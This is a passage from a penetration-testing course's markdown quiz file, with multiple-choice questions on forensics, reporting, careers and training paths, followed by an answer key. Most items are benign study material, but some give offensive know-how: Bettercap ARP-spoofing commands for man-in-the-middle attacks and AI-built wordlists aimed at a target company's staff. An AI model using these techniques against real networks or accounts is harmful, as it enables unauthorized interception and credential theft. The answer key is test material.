
**✅ A) SAE (Dragonfly handshake) replaces PSK 4-way handshake**

WPA3 uses SAE (Simultaneous Authentication of Equals, also known as the Dragonfly handshake), which provides forward secrecy and is resistant to offline dictionary attacks. With WPA2, once you capture the handshake, you can crack it offline. With WPA3-SAE, you must interact with the AP for each password guess, making attacks far slower and more detectable.

</details>

---

### Question 10 — AI Wordlists
**How can AI help generate better password wordlists for a specific target?**

A) AI can hack the target and extract passwords directly  
B) AI replaces the need for wordlists entirely  
C) AI can generate targeted patterns based on company name, location, year founded, employee names, and local culture  
D) AI increases GPU cracking speed  

<details><summary>Answer & Explanation</summary>

**✅ C) AI generates targeted patterns based on target-specific context**

Feed AI: "Generate a wordlist for Acme Corp, founded 2010 in Austin TX, products: WidgetPro and DataFlow. Include company names, products+years, seasons, local sports teams." AI creates custom patterns employees might use. Combine this with general wordlists (rockyou) for comprehensive coverage.

</details>

---

## Module 07: Network Defense, Forensics & Reporting

### Question 1 — Wireshark Filters
**Which Wireshark display filter shows only HTTP POST requests?**

A) `http`  
B) `tcp.port == 80`  
C) `http.request.method == "POST"`  
D) `http.response`  

<details><summary>Answer & Explanation</summary>

**✅ C) `http.request.method == "POST"`**

Display filters use Wireshark's filter syntax. `http` shows all HTTP traffic. `http.request.method == "POST"` narrows to POST requests only (typically form submissions, logins, file uploads). Follow up with "Follow → TCP Stream" to see the full conversation including submitted data.

</details>

---

### Question 2 — Digital Forensics
**What is the PRIMARY goal of digital forensics?**

A) To recover and analyze digital evidence while preserving its integrity for legal proceedings  
B) To hack into systems  
C) To destroy evidence  
D) To speed up computers  

<details><summary>Answer & Explanation</summary>

**✅ A) To recover and analyze digital evidence while preserving its integrity**

Forensics is about finding, preserving, and analyzing digital evidence. Key principles: maintain chain of custody, work on forensic copies (never the original), document everything, and ensure evidence is admissible in court. Tools like `dd`, `dcfldd`, and write-blockers ensure data integrity during acquisition.

</details>

---

### Question 3 — Pentest Reports
**What is the primary audience for the Executive Summary section of a penetration test report?**

A) System administrators  
B) Other penetration testers  
C) Software developers  
D) Non-technical management and executives  

<details><summary>Answer & Explanation</summary>

**✅ D) Non-technical management and executives**

The Executive Summary is for decision-makers who may not understand technical jargon. It should focus on business impact, risk levels, and recommended actions — NOT technical details. Technical findings belong in the detailed "Findings" section for IT staff. The BLUF method (Bottom Line Up Front) works well here.

</details>

---

### Question 4 — MITM Attacks
**Which modern tool is considered the most beginner-friendly for ARP spoofing and MITM attacks?**

A) Wireshark  
B) tcpdump  
C) Bettercap  
D) Ettercap  

<details><summary>Answer & Explanation</summary>

**✅ C) Bettercap**

Bettercap is modern, well-documented, and has an intuitive interactive console. Commands: `net.probe on`, `net.show`, `set arp.spoof.targets <IP>`, `arp.spoof on`. Ettercap is older but still effective. Wireshark captures traffic but doesn't perform MITM. tcpdump is CLI-only packet capture.

</details>

---

### Question 5 — Report Structure
**According to SANS methodology, what follows the Executive Summary in a pentest report?**

A) Findings  
B) Methodology  
C) Remediation Steps  
D) Appendices  

<details><summary>Answer & Explanation</summary>

**✅ B) Methodology**

SANS structure: 1) Executive Summary, 2) Methodology (approach, tools used, scope, limitations, timeline), 3) Detailed Findings (CVSS, description, impact, reproduction steps, evidence, remediation), 4) Appendices (raw tool output, configurations, glossary). The Methodology section builds credibility and explains WHAT you did and HOW.

</details>

---

### Question 6 — Autopsy
**What is Autopsy used for?**

A) Digital forensics — analyzing disk images and recovering deleted files  
B) Network packet capture  
C) Password cracking  
D) Web application scanning  

<details><summary>Answer & Explanation</summary>

**✅ A) Digital forensics — analyzing disk images and recovering deleted files**

Autopsy is the GUI frontend for The Sleuth Kit (TSK). Capabilities: recover deleted files, analyze file systems, extract metadata, build timelines, and generate forensic reports. It works on disk images (.img, .dd, .E01). Access via browser at `http://localhost:9999/autopsy` after running `sudo autopsy`.

</details>

---

### Question 7 — SYN Scan Detection
**In Wireshark, how do you detect a TCP SYN port scan?**

A) Look for many HTTP 200 responses  
B) Filter for DNS queries  
C) Look for ARP requests  
D) Filter for `tcp.flags.syn == 1 && tcp.flags.ack == 0` — many such packets from one IP to many ports  

<details><summary>Answer & Explanation</summary>

**✅ D) Many SYN (no ACK) packets from one IP to many ports**

A SYN scan sends SYN packets to many ports. Filter: `tcp.flags.syn == 1 && tcp.flags.ack == 0`. Then check Statistics → Conversations to see if one IP is hitting many ports on a target. The pattern: rapid SYNs to sequential ports, often with RST responses for closed ports.

</details>

---

### Question 8 — MITRE ATT&CK
**What is the MITRE ATT&CK framework used for?**

A) A programming language  
B) A certification exam  
C) A knowledge base of adversary tactics, techniques, and procedures (TTPs)  
D) A penetration testing tool  

<details><summary>Answer & Explanation</summary>

**✅ C) A knowledge base of adversary tactics, techniques, and procedures**

MITRE ATT&CK (attack.mitre.org) catalogs real-world attack behaviors: Tactics (the "why" — Initial Access, Persistence, Exfiltration), Techniques (the "how" — T1078 Valid Accounts, T1059 Command & Scripting Interpreter). Use it to map your findings: "SQL injection on login page → T1190 Exploit Public-Facing Application."

</details>

---

### Question 9 — Evidence Acquisition
**When acquiring a disk image for forensic analysis, what should you ALWAYS do?**

A) Create a forensic copy (image) and work on the copy, never the original  
B) Boot the suspect machine normally  
C) Delete all files before imaging  
D) Install forensic tools on the suspect machine  

<details><summary>Answer & Explanation</summary>

**✅ A) Create a forensic copy and work on the copy, never the original**

The golden rule of forensics: NEVER work on the original evidence. Create a bit-for-bit copy using `dd`, `dcfldd`, or hardware write-blockers. Hash both original and copy (SHA256) to verify integrity. Any modification to the original destroys its admissibility in court. This preserves the chain of custody.

</details>

---

### Question 10 — AI for Reporting
**What is the most appropriate use of AI in pentest report writing?**

A) Have AI write the entire report without human review  
B) Use AI to generate initial drafts of findings, which a human reviews for accuracy  
C) Skip report writing entirely and send AI output to clients  
D) Use AI only for spell-checking  

<details><summary>Answer & Explanation</summary>

**✅ B) Use AI to generate initial drafts, which a human reviews for accuracy**

AI is excellent at transforming raw tool output into structured, professional language. However: AI can hallucinate, misunderstand technical details, or produce incorrect remediation advice. ALWAYS review AI-generated report content. NEVER send unverified AI output to clients. The human is ultimately responsible for accuracy.

</details>

---

## Module 08: Soft Skills & Career Development

### Question 1 — Communication
**According to the SANS framework, what is the #1 soft skill for cybersecurity professionals?**

A) Communication  
B) Programming ability  
C) Physical fitness  
D) Typing speed  

<details><summary>Answer & Explanation</summary>

**✅ A) Communication**

SANS emphasizes communication as the top soft skill: the ability to explain complex technical risks to non-technical stakeholders (executives, board members, clients). A brilliant technical finding is worthless if you can't communicate its business impact. The best pentesters are also the best communicators.

</details>

---

### Question 2 — BLUF Method
**What does BLUF stand for in professional communication?**

A) Big Long Unnecessary Facts  
B) Better Learning Using Feedback  
C) Bottom Line Up Front  
D) Basic Linux User Functions  

<details><summary>Answer & Explanation</summary>

**✅ C) Bottom Line Up Front**

BLUF means stating the conclusion FIRST, then providing supporting details. Example: "We need to patch 3 critical vulnerabilities immediately" (bottom line), then explain what they are and how to fix them. This respects the reader's time — especially important when communicating with busy executives.

</details>

---

### Question 3 — Career Path
**The OODA Loop decision-making framework stands for:**

A) Open, Operate, Deploy, Analyze  
B) Operate, Observe, Detect, Alert  
C) Organize, Optimize, Deploy, Assess  
D) Observe, Orient, Decide, Act  

<details><summary>Answer & Explanation</summary>

**✅ D) Observe, Orient, Decide, Act**

Developed by military strategist John Boyd, OODA applies to cybersecurity: Observe (what's happening?), Orient (what's the context? what tools do I know?), Decide (best course of action?), Act (execute, then loop back to Observe). It's a continuous feedback loop for decision-making under pressure.

</details>

---

### Question 4 — Job Interview
**When asked "Walk me through how you'd approach a web application pentest," the best answer:**

A) Lists every tool you know  
B) Demonstrates a structured methodology (recon → mapping → vuln discovery → exploitation → reporting)  
C) Says "I'd use Burp Suite"  
D) Describes your certifications  

<details><summary>Answer & Explanation</summary>

**✅ B) Demonstrates a structured methodology**

Interviewers want to see your THINKING PROCESS, not just tool names. A good answer: "I'd start with passive recon (WHOIS, crt.sh, Shodan), then active scanning (Nmap, service enumeration), map the application (Burp proxy, spidering), test for OWASP Top 10 vulnerabilities manually and with tools, exploit confirmed findings, and document everything in a structured report." Show methodology, not a tool list.

</details>

---

### Question 5 — Learning Log
**Why should you maintain a daily cybersecurity learning log?**

A) It's required for certifications  
B) It replaces the need for practice  
C) Employers require it  
D) It reinforces learning, tracks progress, and creates reference material for future you  

<details><summary>Answer & Explanation</summary>

**✅ D) It reinforces learning, tracks progress, and creates reference material**

Writing down what you learned (concepts, commands, mistakes, questions) strengthens memory through active recall. Months later, you can search "how I solved that SQL injection issue" in your own log. It also demonstrates consistent learning when shared publicly. 5 minutes daily > 2 hours weekly.

</details>

---

### Question 6 — Personal Brand
**For a cybersecurity job seeker, which combination is most effective?**

A) GitHub portfolio + blog/CTF write-ups + LinkedIn presence  
B) Certifications only  
C) A resume alone  
D) Only networking at conferences  

<details><summary>Answer & Explanation</summary>

**✅ A) GitHub portfolio + blog/CTF write-ups + LinkedIn presence**

Hiring managers value demonstrable skills over credentials. A GitHub with custom tools and CTF write-ups PROVES you can do the work. A blog documenting your learning journey shows dedication and communication skills. LinkedIn connects you to opportunities. Certs validate knowledge but don't replace showing what you can build.

</details>

---

### Question 7 — Resilience
**You've been stuck on a CTF challenge for 3 hours. What's the best approach?**

A) Give up and look at the solution immediately  
B) Keep trying the same thing until it works  
C) Take a 15-minute break, then approach the problem from a different angle — check your assumptions  
D) Blame the challenge for being broken  

<details><summary>Answer & Explanation</summary>

**✅ C) Take a break, then approach from a different angle**

Cybersecurity requires resilience. When stuck: step away briefly, question your assumptions, try a different tool, research similar challenges, or ask for a hint (not the solution). The "tunnel vision" effect is real — a fresh perspective often reveals what you missed. Every expert was once stuck on challenges you now find easy.

</details>

---

### Question 8 — Continuous Learning
**Which is the most effective way to stay current with cybersecurity threats?**

A) Read one book per year  
B) Follow security news (The Hacker News, BleepingComputer), engage with the community (Twitter/Discord), and practice regularly on labs like HTB/THM  
C) Only rely on formal certifications  
D) Wait for your employer to train you  

<details><summary>Answer & Explanation</summary>

**✅ B) Multichannel continuous learning**

The threat landscape evolves weekly. Stay current through: security news sites, Twitter/X #infosec community, Discord servers, weekly HTB/THM practice, conference talks (YouTube), and experimenting with new tools. Certifications are a foundation; continuous learning is the maintenance. The field demands curiosity — if you don't enjoy learning, cybersecurity may not be for you.

</details>

---

### Question 9 — Portfolio Platform
**Which platform is best for documenting and sharing your cybersecurity projects publicly?**

A) GitHub  
B) Facebook  
C) TikTok  
D) WhatsApp  

<details><summary>Answer & Explanation</summary>

**✅ A) GitHub**

GitHub is the industry standard for sharing code, CTF write-ups, and security tools. It's where hiring managers look for evidence of practical skills. Post: custom scripts, CTF solutions, automation tools, and detailed write-ups. Your GitHub profile IS your portfolio. LinkedIn is for networking; GitHub is for proving you can do the work.

</details>

---

### Question 10 — AI Career Coaching
**How can AI best help with job interview preparation?**

A) Have AI write your entire interview responses to memorize  
B) Have AI attend the interview for you  
C) Skip preparation and rely on AI during the interview  
D) Use AI to conduct mock interviews, giving feedback on your answers  

<details><summary>Answer & Explanation</summary>

**✅ D) Use AI to conduct mock interviews, giving feedback on your answers**

Prompt: "You're a senior hiring manager. Conduct a mock technical interview for a junior pentester role. Ask 5 technical + 2 behavioral questions, one at a time. After each answer, give me a score, what was good, what to improve, and a model answer." This provides safe practice and builds confidence.

</details>

---

## Module 09: Learning Paths by Budget

### Question 1 — Free Path
**Which is entirely free for cybersecurity learning?**

A) SANS SEC560 course  
B) OSCP certification  
C) PortSwigger Web Security Academy  
D) Cobalt Strike  

<details><summary>Answer & Explanation</summary>

**✅ C) PortSwigger Web Security Academy**

PortSwigger Academy (portswigger.net/web-security) offers completely free, high-quality web security training with interactive labs. SANS courses cost $7,000+. OSCP is $1,599+. Cobalt Strike is a commercial C2 framework ($3,500+/year). Free alternatives exist for almost every cybersecurity learning need.

</details>

---

### Question 2 — Certification ROI
**Which certification has the best ROI (cost vs. recognition) for an aspiring penetration tester?**

A) CISSP (requires 5 years experience)  
B) CompTIA A+ (hardware support)  
C) CEH (multiple choice only)  
D) OSCP (PEN-200)  

<details><summary>Answer & Explanation</summary>

**✅ D) OSCP (PEN-200)**

OSCP ($1,599) is widely considered the gold standard for practical penetration testing. It includes a hands-on 24-hour exam where you must actually hack machines — not just answer multiple-choice questions. CEH is theory-only and less respected. CISSP is for management, not pentesting. A+ is for IT support, not security.

</details>

---

### Question 3 — Free VMs
**Where can you download free, intentionally vulnerable VMs for practice?**

A) Amazon.com  
B) VulnHub  
C) Netflix  
D) Microsoft Store  

<details><summary>Answer & Explanation</summary>

**✅ B) VulnHub**

VulnHub.com hosts hundreds of downloadable vulnerable VMs — Metasploitable, Kioptrix, Mr. Robot, and many more. Import into VirtualBox and hack away. Other sources: HackTheBox (online), TryHackMe (online with free rooms), and PortSwigger Academy (web labs). All free.

</details>

---

### Question 4 — Low-Cost Certification
**Which certification includes both training AND the exam for approximately $200?**

A) OSCP  
B) CISSP  
C) eJPT (eLearnSecurity Junior Penetration Tester)  
D) GIAC GPEN  

<details><summary>Answer & Explanation</summary>

**✅ C) eJPT (eLearnSecurity Junior Penetration Tester)**

The eJPT (~$200) includes the INE training course AND the exam voucher. It tests practical skills: basic web app testing, network attacks, and simple exploitation. It's an excellent first certification before tackling OSCP. Completely hands-on exam — no multiple choice.

</details>

---

### Question 5 — AI Budget
**For a $0 budget, which AI tools are available for cybersecurity learning?**

A) Only ChatGPT Enterprise  
B) ChatGPT Free tier, Claude Free tier, ShellGPT (open source), and Ollama (local LLMs)  
C) Only paid tools exist for cybersecurity AI  
D) No AI tools are available for free  

<details><summary>Answer & Explanation</summary>

**✅ B) ChatGPT Free, Claude Free, ShellGPT, Ollama**

The free tier of ChatGPT and Claude provides substantial value. ShellGPT (pip install shell-gpt) is open-source. Ollama lets you run LLMs locally (no internet needed, no data privacy concerns). Even on a $0 budget, you have access to powerful AI learning tools. The limitation is mostly rate limits and context windows, not capability.

</details>

---

### Question 6 — Pro Path Timeline
**According to the course, what's a realistic timeline to go from zero to landing a junior pentester job with the Pro Path?**

A) 1 week  
B) 1-3 months  
C) 6-12 months of intensive study + certifications + portfolio building  
D) 4 years  

<details><summary>Answer & Explanation</summary>

**✅ C) 6-12 months of intensive study + certifications + portfolio building**

With consistent effort (15-20 hours/week), the Pro Path suggests: Months 1-2 = foundations + Security+, Months 3-4 = OSCP preparation, Month 5 = OSCP exam, Month 6 = portfolio building, Months 7-8 = job applications. Realistic: 8-12 months from zero to employed. Anyone claiming "1 week" is misleading.

</details>

---

### Question 7 — Resource Value
**Which free Offensive Security resource teaches Kali Linux from the ground up?**

A) Kali Linux Revealed (PEN-103)  
B) Metasploit Unleashed  
C) OSCP exam  
D) SANS SEC560  

<details><summary>Answer & Explanation</summary>

**✅ A) Kali Linux Revealed (PEN-103)**

Kali Linux Revealed is OffSec's free, comprehensive book/course covering Kali installation, Linux fundamentals, package management, and basic security tools. Metasploit Unleashed teaches Metasploit specifically. Both are free. OSCP and SANS are paid.

</details>

---

### Question 8 — Learning Approach
**What's the recommended time allocation for PRACTICE vs THEORY according to the course?**

A) 90% theory, 10% practice  
B) 50/50  
C) 70% practice, 20% theory, 10% AI tools  
D) 100% practice  

<details><summary>Answer & Explanation</summary>

**✅ C) 70% practice, 20% theory, 10% AI tools**

Cybersecurity is a hands-on discipline. Understanding concepts (theory) is important, but you learn by DOING: hacking VMs, writing scripts, running tools, debugging failures. The 10% AI investment pays off by accelerating both theory understanding and practical problem-solving. "The terminal should be your second home."

</details>

---

### Question 9 — Bug Bounty
**For someone interested in bug bounty hunting, which module should they focus on most?**

A) Module 06 (Password Attacks)  
B) Module 04 (Web Application Security)  
C) Module 07 (Forensics)  
D) Module 01 (Foundations)  

<details><summary>Answer & Explanation</summary>

**✅ B) Module 04 (Web Application Security)**

Bug bounties primarily involve finding web vulnerabilities (XSS, SQLi, CSRF, IDOR, SSRF) in production applications. Module 04 covers OWASP Top 10, Burp Suite, and SQLMap — the core bug bounty toolset. Supplement with PortSwigger Academy's free labs. Bug bounties reward specialization in web and API security.

</details>

---

### Question 10 — Defense Career
**A SOC (Security Operations Center) Analyst is primarily a:**

A) Red Team role (offensive)  
B) Blue Team role (defensive)  
C) Management role  
D) Sales role  

<details><summary>Answer & Explanation</summary>

**✅ B) Blue Team role (defensive)**

SOC Analysts monitor alerts, investigate incidents, triage threats, and respond to attacks — all defensive activities. Red Team = offensive (pentesting, attack simulation). Blue Team = defensive (monitoring, incident response, forensics). Purple Team = collaboration between both. Most entry-level cybersecurity jobs are Blue Team roles.

</details>

---

---

## 📊 Quick Answer Key

### Module 01: Foundations
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | A | B | B | C | B | C | C | C | D | C |

### Module 02: Reconnaissance
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | A | C | B | D | B | A | C | D | B | B |

### Module 03: Vulnerability Analysis
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | D | A | C | B | B | D | A | B | B | C |

### Module 04: Web Application Security
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | A | C | D | B | C | A | D | B | C | B |

### Module 05: Exploitation
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | A | C | B | D | A | C | A | D | B | C |

### Module 06: Password & Wireless
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | A | C | D | B | C | A | D | B | A | C |

### Module 07: Defense & Forensics
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | C | A | D | C | B | A | D | C | A | B |

### Module 08: Soft Skills
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | A | C | D | B | D | A | C | B | A | D |

### Module 09: Budget Paths
| Q | 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|---|---|
| A | C | D | B | C | B | C | A | C | B | B |

---

## 🎯 Scoring Guide

| Score | Rating | Next Step |
|-------|--------|-----------|
| 90-100% | 🏆 Mastery | Move to next module confidently |
| 75-89% | ✅ Proficient | Review missed questions, then advance |
| 60-74% | 📚 Developing | Re-study weak topics before advancing |
| Below 60% | 🔄 Needs Review | Revisit the entire module before retaking |

---

> **💡 Study Tip:** Don't just memorize answers. For each question you miss, go back to the module and practice the relevant lab. Understanding WHY an answer is correct is more valuable than knowing WHICH answer is correct.

**[🔙 Back to Course Home](../README.md)**
